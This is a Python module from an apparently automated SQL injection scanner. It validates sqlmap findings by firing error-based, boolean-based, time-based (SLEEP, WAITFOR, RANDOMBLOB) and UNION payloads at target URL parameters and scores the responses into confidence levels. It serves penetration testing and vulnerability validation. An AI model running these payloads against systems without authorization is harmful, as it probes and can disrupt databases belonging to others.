"""
Validation Node v5  —  Hardened / Precision Phase
Tasks implemented:
  1. Critical DB error promotion → CONFIRMED + confidence >= 85
  2. Boolean baseline disruption detection (baseline > 0, injected == 0)
  3. Hard Policy Gate (classify_finding) — LLM is NEVER the judge
  5. Evidence mandatory gate — no evidence → reportable=False
  6. Validation quorum — min 2 validations, critical error overrides
  7. Reproducibility — 3 attempts, 2/3 must pass
"""

import logging
import time
import json
import requests
from urllib.parse import urlparse, parse_qs, urlencode, urlunparse

logger = logging.getLogger(__name__)
REQUEST_TIMEOUT = 15
SLEEP_DELAY = 5
TIME_TOLERANCE = 2

# ── Task 1: Critical DB error strings ────────────────────────────────────────
CRITICAL_DB_ERRORS = [
    "sqlite_error",
    "mysql syntax",
    "mysql_fetch",
    "ora-",
    "postgresql",
    "pg error",
    "syntax error in",
    "unterminated quoted string",
    "sequelizedatabaseerror",
    "sql syntax",
    "incorrect syntax near",
    "invalid column name",
    "division by zero",
    "unclosed quotation",
]


def _has_critical_db_error(body: str) -> tuple[bool, str]:
    """Return (True, matched_pattern) if body contains a critical DB error."""
    lower = body.lower()
    for sig in CRITICAL_DB_ERRORS:
        if sig in lower:
            # Grab surrounding context for evidence
            idx = lower.find(sig)
            snippet = body[max(0, idx - 20): idx + 120].strip()
            return True, snippet
    return False, ""


# ── Helpers ───────────────────────────────────────────────────────────────────

def _req(url, cookies=None, method="GET", data=None, json_data=None):
    headers = {}
    cs = "; ".join(f"{k}={v}" for k, v in (cookies or {}).items())
    if cs:
        headers["Cookie"] = cs
    if json_data:
        headers["Content-Type"] = "application/json"
    start = time.time()
    try:
        if method == "POST":
            if json_data:
                r = requests.post(url, json=json_data, headers=headers, timeout=REQUEST_TIMEOUT, verify=False)
            else:
                r = requests.post(url, data=data, headers=headers, timeout=REQUEST_TIMEOUT, verify=False)
        else:
            r = requests.get(url, headers=headers, timeout=REQUEST_TIMEOUT, verify=False)
        return {"status": r.status_code, "length": len(r.text), "time": time.time() - start,
                "body": r.text[:5000], "success": True}
    except Exception:
        return {"status": 0, "length": 0, "time": time.time() - start, "body": "", "success": False}


def _inject(url, param, payload):
    p = urlparse(url)
    params = parse_qs(p.query, keep_blank_values=True)
    params[param] = [payload]
    q = urlencode({k: v[0] for k, v in params.items()})
    return urlunparse(p._replace(query=q))


def _count_json_items(body):
    try:
        data = json.loads(body)
        if isinstance(data, dict) and "data" in data:
            data = data["data"]
        if isinstance(data, list):
            return len(data)
    except Exception:
        pass
    return -1


def _is_error_page(body):
    lower = body.lower()
    error_signals = [
        "sqlite_error", "syntax error", "sequelizedatabaseerror",
        "sql error", "mysql error", "pg_error", "oracle error",
        "unrecognized token", "unterminated string",
        "<title>error", "internal server error",
        "stack trace", "traceback",
    ]
    return any(sig in lower for sig in error_signals)


def _is_json_response(body):
    try:
        json.loads(body)
        return True
    except Exception:
        return False


# ── Task 3: Hard Policy Gate ──────────────────────────────────────────────────

def classify_finding(confidence, boolean_valid, timing_valid, error_valid, response_diff, repeatable=True):
    """
    Hard policy gate. LLM is NEVER the judge.
    Returns: status string (CONFIRMED / LIKELY / POSSIBLE / FALSE_POSITIVE)
    """
    passed = sum([bool(boolean_valid), bool(timing_valid), bool(error_valid), bool(response_diff)])

    # Critical DB error → immediate CONFIRMED
    if error_valid:
        return "CONFIRMED"

    # No validations passed → false positive
    if passed == 0:
        return "FALSE_POSITIVE"

    # Task 7: Not reproducible → downgrade
    if not repeatable:
        if passed >= 2 and confidence >= 70:
            return "POSSIBLE"
        return "FALSE_POSITIVE"

    if confidence >= 80 and passed >= 2:
        return "CONFIRMED"

    if confidence >= 50:
        return "LIKELY"

    return "POSSIBLE"


# ── Task 7: Reproducibility wrapper ──────────────────────────────────────────

def _run_with_reproducibility(test_fn, url, param, cookies, attempts=3, required=2):
    """
    Run test_fn `attempts` times. Finding is repeatable if it passes >= `required` times.
    Returns (passed_final, evidence_final, score_final, repeatable)
    """
    successes = 0
    last_passed, last_evidence, last_score = False, {}, 0
    for _ in range(attempts):
        passed, evidence, score = test_fn(url, param, cookies)
        if passed:
            successes += 1
        last_passed, last_evidence, last_score = passed, evidence, score
    repeatable = successes >= required
    # Use the last run's evidence/score if it passed; otherwise keep last
    return last_passed, last_evidence, last_score, repeatable


# ── Test 1: Error-based ───────────────────────────────────────────────────────

def _error_test_single(url, param, cookies):
    """Send malformed SQL. Critical DB errors → auto-promote to CONFIRMED."""
    evidence = {"test": "error", "results": [], "critical_error": None}

    baseline = _req(_inject(url, param, "normaltest123"), cookies)
    if not baseline["success"]:
        return False, evidence, 0

    baseline_is_error = _is_error_page(baseline["body"])
    baseline_is_json = _is_json_response(baseline["body"])

    payloads = [
        "test'",
        'test"',
        "1'",
        "' OR ''='",
        "1' ORDER BY 100-- -",
        "' UNION SELECT NULL--",
        "test\\",
        "test`",
    ]

    best_score = 0
    for payload in payloads:
        r = _req(_inject(url, param, payload), cookies)
        if not r["success"]:
            continue

        result = {
            "payload": payload,
            "status": r["status"],
            "length": r["length"],
            "baseline_status": baseline["status"],
            "baseline_length": baseline["length"],
        }

        score = 0

        # ── Task 1: Check for critical DB errors first ──
        is_critical, err_snippet = _has_critical_db_error(r["body"])
        if is_critical:
            result["critical_db_error"] = True
            result["error_snippet"] = err_snippet
            result["score"] = 100  # Max signal
            evidence["results"].append(result)
            evidence["critical_error"] = err_snippet
            evidence["critical_payload"] = payload
            logger.info(f"[VALIDATE] CRITICAL DB ERROR on '{param}' payload='{payload}': {err_snippet[:80]}")
            return True, evidence, 100  # Immediate exit, max score

        resp_is_error = _is_error_page(r["body"])
        resp_is_json = _is_json_response(r["body"])

        if resp_is_error and not baseline_is_error:
            score += 25
            result["error_page_triggered"] = True
            result["error_snippet"] = r["body"][:200]

        if baseline_is_json and not resp_is_json:
            score += 20
            result["response_type_changed"] = True

        if r["status"] != baseline["status"]:
            score += 15
            result["status_changed"] = True

        len_ratio = r["length"] / max(baseline["length"], 1)
        if len_ratio > 2 or len_ratio < 0.3:
            score += 10
            result["major_length_change"] = True
            result["length_ratio"] = round(len_ratio, 2)

        result["score"] = score
        evidence["results"].append(result)
        best_score = max(best_score, score)

        if score >= 20:
            break

    passed = best_score >= 15
    logger.info(f"[VALIDATE] Error test '{param}': score={best_score} -> {'PASS' if passed else 'FAIL'}")
    return passed, evidence, best_score


def _error_test(url, param, cookies):
    return _error_test_single(url, param, cookies)


# ── Test 2: Boolean-based ─────────────────────────────────────────────────────

def _boolean_test_single(url, param, cookies):
    """Compare true vs false SQL conditions. Also detects query disruption (baseline → 0 items)."""
    evidence = {"test": "boolean", "results": []}

    # ── Task 2: Baseline must be established first ──
    baseline = _req(_inject(url, param, "test"), cookies)
    if not baseline["success"]:
        return False, evidence, 0
    baseline_items = _count_json_items(baseline["body"])

    pairs = [
        ("test' OR '1'='1", "test' AND '1'='2"),
        ("test' OR '1'='1'--", "test' AND '1'='2'--"),
        ("1 OR 1=1", "1 AND 1=2"),
        ("1' OR 1=1-- -", "1' AND 1=2-- -"),
        ("') OR ('1'='1", "') AND ('1'='2"),
        ("test%' OR 1=1-- -", "test%' AND 1=2-- -"),
        ("test' OR 1=1-- -", "test' AND 1=2-- -"),
    ]

    best_score = 0
    for tp, fp in pairs:
        tr = _req(_inject(url, param, tp), cookies)
        fr = _req(_inject(url, param, fp), cookies)
        if not tr["success"] or not fr["success"]:
            continue

        score = 0
        result = {
            "true_payload": tp, "false_payload": fp,
            "true_status": tr["status"], "false_status": fr["status"],
            "true_length": tr["length"], "false_length": fr["length"],
            "baseline_length": baseline["length"],
            "baseline_items": baseline_items,
        }

        if tr["status"] != fr["status"]:
            score += 25
            result["status_diff"] = True

        len_diff = abs(tr["length"] - fr["length"])
        if len_diff > max(20, min(tr["length"], fr["length"]) * 0.05):
            score += 20
            result["length_diff"] = len_diff

        ti = _count_json_items(tr["body"])
        fi = _count_json_items(fr["body"])
        if ti >= 0 and fi >= 0:
            result["true_items"] = ti
            result["false_items"] = fi
            if ti != fi:
                score += 25
                result["json_item_diff"] = True
            if baseline_items >= 0 and ti > baseline_items:
                score += 15
                result["more_than_baseline"] = True

            # ── Task 2: Query disruption — baseline had items, injection broke it ──
            if baseline_items > 0 and ti == 0 and fi == 0:
                score += 25
                result["query_disruption"] = True
                logger.info(f"[VALIDATE] Boolean: query disruption detected on '{param}' (baseline={baseline_items}, injected=0)")

        if tr["length"] > baseline["length"] * 1.3:
            score += 15
            result["inflated_response"] = True

        tr_error = _is_error_page(tr["body"])
        fr_error = _is_error_page(fr["body"])
        if tr_error != fr_error:
            score += 20
            result["error_differential"] = True

        result["score"] = score
        evidence["results"].append(result)
        best_score = max(best_score, score)

    passed = best_score >= 20
    logger.info(f"[VALIDATE] Boolean test '{param}': score={best_score} -> {'PASS' if passed else 'FAIL'}")
    return passed, evidence, best_score


def _boolean_test(url, param, cookies):
    return _boolean_test_single(url, param, cookies)


# ── Test 3: Time-based ────────────────────────────────────────────────────────

def _time_test_single(url, param, cookies):
    evidence = {"test": "time", "results": []}
    baseline = _req(_inject(url, param, "1"), cookies)
    if not baseline["success"]:
        return False, evidence, 0

    payloads = [
        f"1' AND SLEEP({SLEEP_DELAY})-- -",
        f"test' AND SLEEP({SLEEP_DELAY})-- -",
        f"1' AND 1=LIKE('ABCDEFG',UPPER(HEX(RANDOMBLOB(100000000/2))))-- -",
        f"1'; WAITFOR DELAY '0:0:{SLEEP_DELAY}'-- -",
        f"1' AND (SELECT * FROM (SELECT(SLEEP({SLEEP_DELAY})))a)-- -",
    ]

    for p in payloads:
        r = _req(_inject(url, param, p), cookies)
        if not r["success"]:
            continue
        delay = r["time"] - baseline["time"]
        result = {"payload": p, "baseline_time": round(baseline["time"], 2),
                  "response_time": round(r["time"], 2), "delay": round(delay, 2)}
        if delay >= SLEEP_DELAY - TIME_TOLERANCE:
            r2 = _req(_inject(url, param, p), cookies)
            delay2 = r2["time"] - baseline["time"]
            result["confirm_time"] = round(r2["time"], 2)
            result["confirm_delay"] = round(delay2, 2)
            if delay2 >= SLEEP_DELAY - TIME_TOLERANCE:
                result["passed"] = True
                evidence["results"].append(result)
                logger.info(f"[VALIDATE] Time test '{param}': PASS (delay={delay:.1f}s)")
                return True, evidence, 25
        evidence["results"].append(result)

    logger.info(f"[VALIDATE] Time test '{param}': FAIL")
    return False, evidence, 0


def _time_test(url, param, cookies):
    return _time_test_single(url, param, cookies)


# ── Test 4: Response diff ─────────────────────────────────────────────────────

def _response_diff_test_single(url, param, cookies):
    evidence = {"test": "response_diff", "results": []}
    normal = _req(_inject(url, param, "test"), cookies)
    if not normal["success"]:
        return False, evidence, 0

    payloads = ["test'", 'test"', "test\\", "test`", "-1", "0", "99999999"]
    for p in payloads:
        r = _req(_inject(url, param, p), cookies)
        if not r["success"]:
            continue
        result = {"payload": p, "normal_status": normal["status"], "inject_status": r["status"],
                  "normal_length": normal["length"], "inject_length": r["length"]}

        if r["status"] != normal["status"]:
            result["status_changed"] = True
            evidence["results"].append(result)
            logger.info(f"[VALIDATE] ResponseDiff '{param}': PASS (status {normal['status']} -> {r['status']})")
            return True, evidence, 15

        len_ratio = r["length"] / max(normal["length"], 1)
        if len_ratio > 2 or len_ratio < 0.3:
            result["major_length_change"] = True
            result["length_ratio"] = round(len_ratio, 2)
            evidence["results"].append(result)
            logger.info(f"[VALIDATE] ResponseDiff '{param}': PASS (length ratio={len_ratio:.1f})")
            return True, evidence, 15

        if _is_json_response(normal["body"]) and not _is_json_response(r["body"]):
            result["type_changed"] = True
            evidence["results"].append(result)
            logger.info(f"[VALIDATE] ResponseDiff '{param}': PASS (JSON -> non-JSON)")
            return True, evidence, 15

        evidence["results"].append(result)

    logger.info(f"[VALIDATE] ResponseDiff '{param}': FAIL")
    return False, evidence, 0


def _response_diff_test(url, param, cookies):
    return _response_diff_test_single(url, param, cookies)


# ── Confidence Engine ─────────────────────────────────────────────────────────

def calculate_confidence(sqlmap_hit, error_score, boolean_score, time_score, diff_score,
                         critical_error=False, repeatable=True):
    score = 0
    breakdown = {}

    if sqlmap_hit:
        score += 40
        breakdown["sqlmap_signal"] = 40

    # ── Task 1: Critical error boosts ──
    if critical_error:
        score += 40
        breakdown["critical_db_error"] = 40
    else:
        es = min(error_score, 25)
        if es > 0:
            score += es
            breakdown["error_validation"] = es

    bs = min(boolean_score, 25)
    if bs > 0:
        score += bs
        breakdown["boolean_validation"] = bs

    ts = min(time_score, 20)
    if ts > 0:
        score += ts
        breakdown["time_validation"] = ts

    ds = min(diff_score, 15)
    if ds > 0:
        score += ds
        breakdown["response_diff"] = ds

    # ── Task 7: Repeatability bonus ──
    if repeatable:
        score += 5
        breakdown["repeatability"] = 5

    final = min(score, 100)

    # ── Task 1: Critical error → floor at 85 ──
    if critical_error:
        final = max(final, 85)

    return final, breakdown


def classify(confidence, boolean_valid, timing_valid, error_valid, diff_valid, repeatable=True):
    """Thin wrapper around the hard policy gate for legacy callers."""
    return classify_finding(confidence, boolean_valid, timing_valid, error_valid, diff_valid, repeatable)


# ── Task 5: Evidence quality check ───────────────────────────────────────────

def _has_meaningful_evidence(evidence):
    """
    Task 5: Evidence is required. Returns True only if at least one
    test has a concrete result (payload + observable change).
    """
    for test_key in ["error", "boolean", "time", "response_diff"]:
        results = evidence.get(test_key, {}).get("results", [])
        for r in results:
            if r.get("score", 0) > 0 or r.get("passed") or r.get("critical_db_error") \
                    or r.get("error_page_triggered") or r.get("status_changed") \
                    or r.get("major_length_change") or r.get("json_item_diff") \
                    or r.get("query_disruption") or r.get("type_changed"):
                return True
    # Critical error evidence
    if evidence.get("error", {}).get("critical_error"):
        return True
    return False


# ── Main validation ───────────────────────────────────────────────────────────

def validate_findings(state):
    sqlmap_results = state.get("sqlmap_results", [])
    cookies = state.get("cookies", {})
    auth_token = state.get("auth_token")
    if auth_token:
        cookies = {**cookies, "token": auth_token}

    findings = []
    seen = set()

    logger.info(f"[VALIDATE] Validating {len(sqlmap_results)} candidates")
    if not sqlmap_results:
        return {"findings": [], "current_step": "deep_scan"}

    for i, result in enumerate(sqlmap_results):
        endpoint = result["endpoint"]
        param = result["parameter"]

        ep_path = urlparse(endpoint).path
        dk = f"{ep_path}:{param}"
        if dk in seen:
            logger.info(f"[VALIDATE] Skipping duplicate: '{param}' at {ep_path}")
            continue
        seen.add(dk)

        logger.info(f"[VALIDATE] ({i + 1}/{len(sqlmap_results)}) '{param}' at {endpoint}")

        # ── Run all 4 tests ──
        ep, e_evidence, e_score = _error_test(endpoint, param, cookies)
        bp, b_evidence, b_score = _boolean_test(endpoint, param, cookies)
        tp, t_evidence, t_score = _time_test(endpoint, param, cookies)
        dp, d_evidence, d_score = _response_diff_test(endpoint, param, cookies)

        critical_error = bool(e_evidence.get("critical_error"))
        critical_snippet = e_evidence.get("critical_error", "")
        critical_payload = e_evidence.get("critical_payload", "")

        # ── Task 7: Reproducibility for error test (most important) ──
        repeatable = True
        if ep and not critical_error:
            # Only re-run non-critical error detections for reproducibility
            ep2, _, _ = _error_test_single(endpoint, param, cookies)
            ep3, _, _ = _error_test_single(endpoint, param, cookies)
            repeatable = sum([ep, ep2, ep3]) >= 2
        elif not ep and not bp and not tp and not dp:
            repeatable = False

        # ── Task 6: Validation quorum ──
        valid_count = sum([bool(ep), bool(bp), bool(tp), bool(dp)])
        if valid_count < 2 and not critical_error:
            # Below quorum — will be classified by policy gate
            logger.info(f"[VALIDATE] '{param}': quorum not met (valid_count={valid_count}), policy gate will decide")

        # sqlmap_confirmed=True → +40 bonus; False → sqlmap timed out or missed it
        sqlmap_hit = result.get("sqlmap_confirmed", True)  # legacy results default to True

        confidence, breakdown = calculate_confidence(
            sqlmap_hit, e_score, b_score, t_score, d_score,
            critical_error=critical_error, repeatable=repeatable
        )

        # ── Task 3: Hard policy gate decides status ──
        status = classify_finding(confidence, bp, tp, ep, dp, repeatable)

        # Map status to risk
        risk_map = {"CONFIRMED": "Critical", "LIKELY": "High", "POSSIBLE": "Medium", "FALSE_POSITIVE": "Info"}
        risk = risk_map.get(status, "Info")

        evidence = {
            "error": e_evidence, "boolean": b_evidence,
            "time": t_evidence, "response_diff": d_evidence,
        }

        if critical_error:
            evidence["critical_db_error"] = {
                "payload": critical_payload,
                "error_snippet": critical_snippet,
            }

        # ── Task 5: Evidence mandatory gate ──
        reportable = _has_meaningful_evidence(evidence)
        if not reportable:
            logger.warning(f"[VALIDATE] '{param}' at {ep_path}: NO meaningful evidence → not reporting")
            continue

        injection_type = result.get("injection_type", "unknown")
        if critical_error and "error" not in injection_type.lower():
            injection_type = "Error-based SQL Injection"

        finding = {
            "endpoint": endpoint, "parameter": param,
            "injection_type": injection_type,
            "sqlmap_raw": result.get("sqlmap_raw", ""),
            "sqlmap_confirmed": sqlmap_hit,
            "boolean_validated": bp, "time_validated": tp,
            "error_validated": ep, "diff_validated": dp,
            "confidence": confidence, "confidence_breakdown": breakdown,
            "status": status, "risk": risk,
            "repeatable": repeatable,
            "valid_count": valid_count,
            "critical_error": critical_error,
            "evidence": evidence,
        }

        findings.append(finding)
        logger.info(
            f"[VALIDATE] '{param}' -> {status} "
            f"(confidence={confidence}% quorum={valid_count}/4 "
            f"critical={critical_error} repeatable={repeatable} sqlmap={sqlmap_hit})"
        )

    return {"findings": findings, "current_step": "deep_scan"}
